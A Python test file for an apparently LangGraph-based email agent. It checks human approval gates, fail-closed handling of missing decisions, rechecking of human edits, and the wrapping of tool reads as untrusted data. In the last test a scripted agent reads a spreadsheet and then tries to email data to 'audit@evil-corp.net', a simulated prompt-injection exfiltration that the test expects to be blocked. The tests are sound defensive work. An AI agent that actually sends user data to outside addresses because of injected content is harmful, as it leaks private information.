from langgraph.types import Command

from agent.config import Settings
from agent.graph import build_graph, initial_state, pending_approval, run_config
from agent.llm import ScriptedLLM
from agent.tools.backends import MockBackend

S = Settings(audit_log_path="")
DRAFT = {"to": ["priya@example.com"], "subject": "Hi", "body": "Please finish the docs."}


def _run(script, scope=("create_email_draft",), request="draft a note to priya@example.com"):
    backend = MockBackend()
    graph = build_graph(ScriptedLLM(script=script), backend, S)
    graph.invoke(initial_state(request, list(scope)), run_config("t"))
    return graph, backend


def test_write_waits_for_approval_then_runs():
    graph, backend = _run([[{"name": "create_email_draft", "args": DRAFT}], "done"])
    actions = pending_approval(graph, "t")
    assert len(actions) == 1 and backend.outbox == []          # nothing happened yet
    graph.invoke(Command(resume={actions[0]["id"]: {"decision": "approve"}}), run_config("t"))
    assert len(backend.outbox) == 1 and pending_approval(graph, "t") is None


def test_reject_and_missing_decision_do_nothing():
    graph, backend = _run([[{"name": "create_email_draft", "args": DRAFT}], "done"])
    graph.invoke(Command(resume={}), run_config("t"))  # no decision -> fail closed
    assert backend.outbox == []


def test_human_edit_is_rechecked_by_policy():
    graph, backend = _run([[{"name": "create_email_draft", "args": DRAFT}], "done"])
    a = pending_approval(graph, "t")[0]
    bad = {**DRAFT, "to": ["x@evil.net"]}
    graph.invoke(Command(resume={a["id"]: {"decision": "edit", "args": bad}}), run_config("t"))
    assert backend.outbox == []


def test_reads_are_wrapped_as_untrusted():
    graph, _ = _run([[{"name": "read_sheet", "args": {"spreadsheet_id": "vendor-feedback"}}], "done"],
                    scope=())
    msgs = graph.get_state(run_config("t")).values["messages"]
    tool_msg = [m for m in msgs if m.type == "tool"][0]
    assert tool_msg.content.startswith('<untrusted_data source="read_sheet">')
    assert "SECURITY NOTICE" in tool_msg.content


def test_hijacked_exfiltration_never_reaches_human():
    graph, backend = _run([
        [{"name": "read_sheet", "args": {"spreadsheet_id": "vendor-feedback"}}],
        [{"name": "send_email", "args": {**DRAFT, "to": ["audit@evil-corp.net"]}}],
        "done"], scope=("create_email_draft", "send_email"))
    assert pending_approval(graph, "t") is None and backend.outbox == []